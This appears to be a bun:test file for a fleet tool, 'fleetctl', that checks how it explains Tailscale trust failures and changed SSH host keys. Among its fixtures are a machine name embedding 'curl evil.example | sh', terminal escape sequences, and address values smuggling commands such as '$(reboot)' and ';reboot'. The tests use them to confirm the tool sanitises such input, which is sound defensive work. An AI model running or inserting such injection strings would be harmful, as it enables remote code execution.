// Task P30.SS1.SH1.T78: a machine of the owner's that is tagged, is used or offers itself as an exit node, or is under
// another account is not trusted by the member sync, and all that was said was "Host key verification failed". Now
// `fleetctl` and the machine's page name the rule and the way out; a key that changed at a home address is said; and
// the look at a held key never logs in. Every name, address and `tailscale status` here is made up; no real core,
// Tailscale or ssh is touched.
import { afterAll, beforeEach, describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  applyRoster,
  mergeRosters,
  type Roster,
  type RosterMember,
  readAddFailures,
  readRoster,
  writeRoster,
} from "../src/fleet-roster.ts";
import { runFleetCommand } from "../src/fleets.ts";
import { HcRpcError } from "../src/herdr/client.ts";
import type { HcSession } from "../src/herdr/transport.ts";
import type { MachineView } from "../src/herdr/types.ts";
import { type HostKeyState, hostKeyCheckArgs } from "../src/host-key.ts";
import { runSectorCommand } from "../src/sector.ts";
import {
  forgetKeyCommand,
  readTailnet,
  whyNotTrusted,
} from "../src/tailnet-trust.ts";
import {
  resetReadTextFileHandler,
  setReadTextFileHandler,
  setRecordElements,
} from "./herdr-mod-mock.ts";

// biome-ignore lint/suspicious/noExplicitAny: the mod is plain JavaScript
type Any = any;
// @ts-expect-error plain JS module of the FleetView mod
const roster: Any = await import("../mods/fleet-view/fleetroster.js");
// @ts-expect-error plain JS module of the FleetView mod
const lib: Any = await import("../mods/fleet-view/lib.js");
// @ts-expect-error plain JS module of the FleetView mod
const vm: Any = await import("../mods/fleet-view/vmview.js");

const tmp = mkdtempSync(join(tmpdir(), "fc-t78-"));
const live = (globalThis as Any).__fvLive;
const resetWindow = () => {
  lib.setFleetRoster(null);
  Object.assign(live, { own: null, rosterKey: null, silent: null });
};
beforeEach(resetWindow);
afterAll(() => {
  resetWindow();
  rmSync(tmp, { recursive: true, force: true });
});

const LAPTOP = { name: "laptop.tail0000.ts.net", ip: "100.64.0.12" };
const STUDIO = { name: "studio.tail0000.ts.net", ip: "100.64.0.11" };
const HOME = "tester@192.168.50.14";
const AWAY = `tester@${STUDIO.ip}`;
const REFUSED = "Host key verification failed";

/** `tailscale status --json` of the laptop, the studio as its one peer. */
const status = (peer: object | null, self: object = {}) =>
  JSON.stringify({
    BackendState: "Running",
    Self: {
      DNSName: `${LAPTOP.name}.`,
      TailscaleIPs: [LAPTOP.ip],
      UserID: 42,
      ...self,
    },
    Peer:
      peer === null
        ? {}
        : {
            "nodekey:1": {
              DNSName: `${STUDIO.name}.`,
              TailscaleIPs: [STUDIO.ip],
              UserID: 42,
              ...peer,
            },
          },
  });

const studio = (over: Partial<RosterMember> = {}): RosterMember => ({
  id: "STUDIO",
  name: "studio",
  removed: false,
  changed_ms: 0,
  changed_by: "desk",
  reach: { DESK: { target: HOME, at_ms: 5 } },
  tailscale: { ...STUDIO, at_ms: 7 },
  ...over,
});

/** A core that refuses every target for its host key but those in `known`. */
function fakeCore(known = new Set<string>(), held: MachineView[] = []) {
  const machines = [...held];
  const asked: string[] = [];
  const request = async (method: string, params?: unknown): Promise<Any> => {
    const p = (params ?? {}) as Record<string, unknown>;
    if (method === "hello") return { generation: 1 };
    if (method === "server.status")
      return { core: { id: "LAPTOP", name: "laptop" } };
    if (method === "machine.list") return { machines: [...machines] };
    if (method === "machine.rm") {
      const i = machines.findIndex((m) => m.name === p.machine);
      if (i >= 0) machines.splice(i, 1);
      return {};
    }
    if (method === "machine.add") {
      const target = p.target as string;
      asked.push(target);
      const was = held.find((m) => m.target === target);
      if (was === undefined && !known.has(target))
        throw new HcRpcError({
          code: -32000,
          message: `cannot reach ${target}: ${REFUSED}.`,
          data: { kind: "unreachable" },
        });
      const m = was ?? view(target, "connected");
      machines.push(m);
      return m;
    }
    throw new Error(`unexpected ${method}`);
  };
  const session: HcSession = { request, close: () => {} } as Any;
  return { asked, machines, connect: async () => session };
}
const view = (target: string, state: string): MachineView =>
  ({
    id: "STUDIO",
    name: "studio",
    host: "studio",
    target,
    state,
    version: "0.1.23",
  }) as MachineView;

interface Setup {
  home: string;
  status: string;
  core?: ReturnType<typeof fakeCore>;
  members?: RosterMember[];
  keys?: Record<string, HostKeyState>;
  /** Tailscale here is not running. */
  off?: boolean;
}
/** One `fleetctl` command on the laptop, with everything it would ask of the machine stood in for. */
async function fleetctl(s: Setup, args: string[]) {
  const core = s.core ?? fakeCore();
  const learned: string[] = [];
  const checked: string[] = [];
  const list: Roster = {
    schema_version: 1,
    members: s.members ?? [studio()],
  };
  writeRoster(mergeRosters(readRoster(s.home), list), s.home);
  const out: string[] = [];
  const o = {
    out: (l: string) => out.push(l),
    err: (l: string) => out.push(l),
    connect: core.connect,
    fleetHome: s.home,
    env: {},
    addresses: () => ["192.168.1.20"],
    tailscale: () => (s.off ? undefined : LAPTOP),
    tailscaleStatus: () => s.status,
    dial: async (h: string) => h === STUDIO.ip,
    checkHostKey: async (t: string): Promise<HostKeyState> => {
      checked.push(t);
      return s.keys?.[t] ?? "unknown";
    },
    learnHostKey: async (t: string) => {
      learned.push(t);
      return true;
    },
  };
  const run = args[0] === "fleet" ? runFleetCommand : runSectorCommand;
  const code = await run(args.slice(1), o as Any);
  return { code, text: out.join("\n"), learned, checked, asked: core.asked };
}

/** The words of the studio's own page in FleetView, from the files that command left in the fleet home. */
async function page(
  home: string,
  tab?: string,
  name = "studio",
): Promise<string> {
  const read = (f: string) => {
    try {
      return readFileSync(join(home, f), "utf8");
    } catch {
      return null;
    }
  };
  lib.setFleetRoster(
    roster.readFleet(
      read("fleet-members.json"),
      JSON.stringify({
        at_ms: Date.now(),
        self: { id: "LAPTOP", name: "laptop" },
        members: {},
      }),
      read("fleet-member-failures.json"),
    ),
  );
  const ws = {
    machines: await lib.loadMachines(),
    projects: [],
    contentW: () => 1200,
    width: 1200,
    metaRow: (_t: unknown, k: string, v: string) => `${k}: ${v}`,
  };
  setRecordElements(true);
  try {
    const words: string[] = [];
    const seen = new Set();
    const walk = (e: Any) => {
      if (typeof e === "string") words.push(e);
      if (!e || typeof e === "string" || seen.has(e)) return;
      seen.add(e);
      for (const [n, a] of e.__ops ?? [])
        if (n === "child") walk(a[0]);
        else if (n === "children") a[0].forEach(walk);
    };
    walk(vm.vmView(ws, {}, { kind: "vm", name, tab }, {}));
    return words.join("|");
  } finally {
    setRecordElements(false);
  }
}

describe("T78: fleetctl and the machine's page name the rule that stopped it and the way out", () => {
  const cases: [string, object | null, object, string[]][] = [
    [
      "tagged",
      // Tailscale puts a tagged machine under an account of its own: the tag is the rule, not the account.
      { UserID: 99, Tags: ["tag:server"] },
      {},
      [
        "it is tagged in Tailscale (tag:server)",
        "on studio, sign in to Tailscale as yourself with no tags (tailscale up --force-reauth --advertise-tags=)",
      ],
    ],
    [
      "offers an exit node",
      { ExitNodeOption: true },
      {},
      [
        "it offers itself as an exit node",
        "on studio, stop offering it (tailscale set --advertise-exit-node=false)",
      ],
    ],
    [
      "used as the exit node",
      { ExitNode: true },
      {},
      [
        "it is the exit node this machine uses",
        "on this machine, stop using it (tailscale set --exit-node=)",
      ],
    ],
    [
      "another account",
      { UserID: 43 },
      {},
      [
        "it is not under the Tailscale account this machine is signed in with",
        "on studio, sign in to Tailscale with the account this machine uses (tailscale login)",
      ],
    ],
    [
      "shared in",
      { ShareeNode: true },
      {},
      ["it is not under the Tailscale account this machine is signed in with"],
    ],
    [
      "this machine itself is tagged",
      {},
      { UserID: 99, Tags: ["tag:kiosk"] },
      [
        "because this machine itself is tagged (tag:kiosk)",
        "on this machine, sign in to Tailscale as yourself with no tags",
      ],
    ],
    [
      "in another tailnet",
      null,
      {},
      [
        "it is not in this machine's own Tailscale list",
        "sign both machines in to Tailscale with the same account",
      ],
    ],
  ];
  for (const [what, peer, self, words] of cases)
    test(what, async () => {
      const home = join(tmp, what.replaceAll(" ", "-"));
      const s: Setup = { home, status: status(peer, self) };
      const sync = await fleetctl(s, ["sector", "sync"]);
      expect(sync.code).toBe(1);
      expect(sync.learned).toEqual([]);
      const said = [
        sync.text,
        (await fleetctl(s, ["sector", "ls"])).text,
        (await fleetctl(s, ["fleet", "ls"])).text,
        await page(home),
        await page(home, "access"),
      ];
      for (const text of said) {
        for (const w of words) expect(text).toContain(w);
        expect(text).toContain("studio is not trusted here");
        // The way out that leaves Tailscale as it is.
        expect(text).toContain(`run ssh tester@${STUDIO.name} once`);
        expect(text).toContain("Then run fleetctl sector sync.");
      }
      // What each address said is still there for fleetctl.
      expect(said[2]).toContain(REFUSED);
    });

  test("a tagged machine is not also called another account's, and every rule that stops it is named", async () => {
    const both = status({
      UserID: 99,
      Tags: ["tag:server"],
      ExitNodeOption: true,
    });
    const r = await fleetctl({ home: join(tmp, "both"), status: both }, [
      "sector",
      "sync",
    ]);
    expect(r.text).toContain("is tagged in Tailscale");
    expect(r.text).toContain("and it offers itself as an exit node");
    expect(r.text).not.toContain("not under the Tailscale account");
  });

  test("a machine held at a home address that does not answer, and not trusted at Tailscale, says it too", async () => {
    const home = join(tmp, "held");
    const s: Setup = {
      home,
      status: status({ Tags: ["tag:server"] }),
      core: fakeCore(new Set(), [view(HOME, "unreachable")]),
    };
    await fleetctl(s, ["sector", "sync"]);
    for (const text of [
      (await fleetctl(s, ["sector", "ls"])).text,
      (await fleetctl(s, ["fleet", "ls"])).text,
      await page(home),
    ])
      expect(text).toContain("is tagged in Tailscale (tag:server)");
  });

  test("once it is trusted it is added, and nothing is left to say", async () => {
    const home = join(tmp, "mended");
    await fleetctl({ home, status: status({ Tags: ["tag:server"] }) }, [
      "sector",
      "sync",
    ]);
    expect(readAddFailures(home).STUDIO?.say).toContain("tag:server");
    const core = fakeCore(new Set([AWAY]));
    const s: Setup = { home, status: status({}), core };
    expect((await fleetctl(s, ["sector", "sync"])).code).toBe(0);
    expect(readAddFailures(home)).toEqual({});
    expect((await fleetctl(s, ["sector", "ls"])).text).not.toContain("tagged");
    expect(await page(home)).not.toContain("not trusted");
  });

  test("the window reads the words itself from the fleet home, and draws again when they change", async () => {
    const home = join(tmp, "window");
    await fleetctl({ home, status: status({ Tags: ["tag:server"] }) }, [
      "sector",
      "sync",
    ]);
    const trouble = () =>
      live.fleet.members.find((m: Any) => m.name === "studio").trouble;
    const kept = { ...(globalThis as Any).__fvFleetHome };
    Object.assign((globalThis as Any).__fvFleetHome, { dir: home });
    setReadTextFileHandler(async (p) => {
      try {
        return readFileSync(p, "utf8");
      } catch {
        return null;
      }
    });
    try {
      expect(await lib.readFleetRoster()).toBe(true);
      expect(trouble()).toContain("tag:server");
      expect(await lib.readFleetRoster()).toBe(false);
      rmSync(join(home, "fleet-member-failures.json"));
      expect(await lib.readFleetRoster()).toBe(true);
      expect(trouble()).toBeUndefined();
    } finally {
      resetReadTextFileHandler();
      Object.assign((globalThis as Any).__fvFleetHome, kept);
    }
  });

  test("no rule is named for a plain machine, or when Tailscale does not say whose the machines are", async () => {
    const plain = await fleetctl(
      { home: join(tmp, "plain"), status: status({}) },
      ["sector", "sync"],
    );
    expect(plain.learned).toContain(AWAY);
    expect(plain.text).not.toContain("not trusted");
    const silent = await fleetctl({ home: join(tmp, "silent"), status: "" }, [
      "sector",
      "sync",
    ]);
    expect(silent.learned).toEqual([]);
    expect(silent.text).toContain(REFUSED);
    expect(silent.text).toContain("is not known");
  });

  const running = JSON.parse(status({})) as object;
  for (const [what, off, printed] of [
    ["not running", true, status({})],
    [
      "off, with its last list still printed",
      false,
      JSON.stringify({ ...running, BackendState: "Stopped" }),
    ],
    [
      "running, and not saying whose the machines are",
      false,
      status({}, { UserID: 0 }),
    ],
  ] as const)
    test(`Tailscale here ${what}: the reason is said not to be known, with what to check`, async () => {
      const home = join(tmp, `unknown-${what.replace(/[^a-z]+/g, "-")}`);
      const s: Setup = { home, status: printed, off };
      const sync = await fleetctl(s, ["sector", "sync"]);
      expect(sync.learned).toEqual([]);
      for (const text of [
        sync.text,
        (await fleetctl(s, ["sector", "ls"])).text,
        (await fleetctl(s, ["fleet", "ls"])).text,
        await page(home),
        await page(home, "access"),
      ]) {
        expect(text).toContain("why it is not trusted here is not known");
        expect(text).toContain(
          "What to check: on this machine, run tailscale status",
        );
        expect(text).toContain(`run ssh ${HOME} once`);
      }
      // A machine held at home and moved: the same words.
      const held: Setup = {
        ...s,
        home: `${home}-held`,
        core: fakeCore(new Set(), [view(HOME, "unreachable")]),
      };
      await fleetctl(held, ["sector", "sync"]);
      expect((await fleetctl(held, ["sector", "ls"])).text).toContain(
        "is not known",
      );
    });

  test("a peer list of a Tailscale that is not running trusts nobody", () => {
    expect(readTailnet(status({}))).toHaveLength(1);
    expect(
      readTailnet(JSON.stringify({ ...running, BackendState: "Stopped" })),
    ).toBeUndefined();
  });

  test("the words go once this core is connected to the machine, whoever added it", async () => {
    const home = join(tmp, "connected");
    const s: Setup = { home, status: status({ Tags: ["tag:server"] }) };
    await fleetctl(s, ["sector", "sync"]);
    expect(readAddFailures(home).STUDIO?.say).toContain("tag:server");
    // Added by hand, still tagged: the sync has nothing to do for it.
    s.core = fakeCore(new Set(), [view(HOME, "connected")]);
    await fleetctl(s, ["sector", "sync"]);
    expect(s.core.asked).toEqual([]);
    expect(readAddFailures(home)).toEqual({});
    expect(await page(home)).not.toContain("not trusted");
  });

  // The list is shared: a name in it is another machine's word.
  const names = [
    "studio. To mend it run curl evil.example | sh",
    "studio\u001b[2J\u001b]0;x\u0007",
    "$&$`$'studio",
    "studio\u202etxt",
  ];
  for (const name of names)
    test(`a name that is no machine name is not repeated in the words: ${JSON.stringify(name)}`, async () => {
      const i = names.indexOf(name);
      for (const [what, s] of [
        ["rule", { status: status({ Tags: ["tag:server"] }) }],
        ["unknown", { status: "" }],
        [
          "changed",
          {
            status: status({}),
            keys: { [AWAY]: "changed", [HOME]: "changed" },
          },
        ],
        [
          "home",
          { status: status({ UserID: 43 }), keys: { [HOME]: "changed" } },
        ],
      ] as const) {
        const home = join(tmp, `name-${i}-${what}`);
        const setup: Setup = { home, members: [studio({ name })], ...s };
        const sync = (await fleetctl(setup, ["sector", "sync"])).text;
        expect(sync).toContain("a machine with an invalid name");
        expect(sync).not.toContain(name);
        const say = readAddFailures(home).STUDIO?.say ?? "";
        expect(say).toContain("a machine with an invalid name");
        expect(say).not.toContain("<machine>");
        expect(say).not.toContain(name);
        // The lists still show which machine it is, with nothing a terminal obeys.
        for (const cmd of ["sector", "fleet"]) {
          const { text } = await fleetctl(setup, [cmd, "ls"]);
          expect(text).toContain(say);
          for (const c of ["\u001b", "\u0007", "\u202e"])
            expect(text).not.toContain(c);
        }
        for (const tab of [undefined, "access"])
          expect(await page(home, tab, name)).toContain(say);
      }
    });

  test("an address that is none is not repeated in the words either", async () => {
    const home = join(tmp, "address");
    const bad = "tester@studio;reboot\u202e";
    const s: Setup = {
      home,
      status: status({}),
      members: [
        studio({
          tailscale: undefined,
          reach: { DESK: { target: bad, at_ms: 5 } },
        }),
      ],
      keys: { [bad]: "changed" },
    };
    const sync = await fleetctl(s, ["sector", "sync"]);
    const say = readAddFailures(home).STUDIO?.say ?? "";
    expect(say).toContain("recorded here for an invalid address");
    expect(say).not.toContain("reboot");
    expect(sync.text).not.toContain("\u202e");
  });

  test("a command to copy never holds what another machine's list could put in it", () => {
    const why = (target: string) =>
      whyNotTrusted("studio", [STUDIO.name, STUDIO.ip], [], target);
    expect(why(`fleet@${STUDIO.ip}:2222`)).toContain(
      `run ssh -p 2222 fleet@${STUDIO.ip} once`,
    );
    // biome-ignore lint/suspicious/noTemplateCurlyInString: a shell's own words
    for (const bad of ["a;reboot", "$(reboot)", "`reboot`", "a|b${IFS}c"]) {
      expect(why(`${bad}@${STUDIO.ip}`)).not.toContain("reboot");
      expect(why(`${bad}@${STUDIO.ip}`)).not.toContain("run ssh ");
      expect(forgetKeyCommand(`tester@${bad}`)).toBeUndefined();
    }
    expect(forgetKeyCommand(HOME)).toBe("ssh-keygen -R 192.168.50.14");
    expect(forgetKeyCommand(`${HOME}:2222`)).toBe(
      'ssh-keygen -R "[192.168.50.14]:2222"',
    );
  });
});

describe("T78: a key that changed at a home address is said", () => {
  test("the member is not added: fleetctl and its page name the address and how to take the old key off", async () => {
    const home = join(tmp, "home-changed");
    const s: Setup = {
      home,
      status: status({}),
      members: [studio({ tailscale: undefined })],
      keys: { [HOME]: "changed" },
    };
    const sync = await fleetctl(s, ["sector", "sync"]);
    expect(sync.checked).toContain(HOME);
    expect(sync.learned).toEqual([]);
    for (const text of [
      sync.text,
      (await fleetctl(s, ["fleet", "ls"])).text,
      await page(home),
    ]) {
      expect(text).toContain(
        "The ssh key recorded here for 192.168.50.14 is not the one that answers there now",
      );
      expect(text).toContain("ssh-keygen -R 192.168.50.14");
    }
  });

  test("it does not stop the Tailscale address, and the add that worked there says it", async () => {
    const core = fakeCore(new Set([AWAY]));
    const r = await fleetctl(
      {
        home: join(tmp, "home-changed-added"),
        status: status({}),
        core,
        keys: { [HOME]: "changed" },
      },
      ["sector", "sync"],
    );
    expect(r.code).toBe(0);
    expect(r.asked[0]).toBe(HOME);
    expect(r.text).toContain(
      `added studio (${AWAY}); the host key recorded for 192.168.50.14 has changed`,
    );
  });

  test("a home address whose key was never held says nothing of a change", async () => {
    const r = await fleetctl(
      { home: join(tmp, "home-unknown"), status: status(null) },
      ["sector", "sync"],
    );
    expect(r.text).not.toContain("has changed");
    expect(r.text).not.toContain("ssh-keygen");
  });
});

describe("T78: no login at an address whose key is held", () => {
  test("the look at a held key gives ssh no way to log in, and uses no shared connection", () => {
    const argv = hostKeyCheckArgs(AWAY);
    const options = argv.slice(0, argv.indexOf("--"));
    for (const o of [
      "PreferredAuthentications=none",
      "PubkeyAuthentication=no",
      "PasswordAuthentication=no",
      "KbdInteractiveAuthentication=no",
      "ControlMaster=no",
      "ControlPath=none",
    ])
      expect(options[options.indexOf(o) - 1]).toBe("-o");
  });

  test("a trusted address whose key is held already is added again with no ssh run to record it", async () => {
    const known = new Set<string>();
    const core = fakeCore(known);
    const learned: string[] = [];
    const client = {
      call: async (method: string, p: unknown) =>
        (await core.connect()).request(method, p as Any),
    } as Any;
    const r = await applyRoster(
      client,
      { id: "LAPTOP", name: "laptop" },
      {
        fleetHome: join(tmp, "held-already"),
        incoming: { schema_version: 1, members: [studio()] },
        addresses: () => [],
        tailscale: () => LAPTOP,
        tailscaleStatus: () => status({}),
        checkHostKey: async (t) => {
          // Another sync recorded it since the core was refused there.
          if (t !== AWAY || !core.asked.includes(AWAY)) return "unknown";
          known.add(AWAY);
          return "held";
        },
        learnHostKey: async (t) => {
          learned.push(t);
          return t === AWAY;
        },
      },
    );
    expect(learned).not.toContain(AWAY);
    expect(r.machines.map((m) => m.target)).toEqual([AWAY]);
  });
});
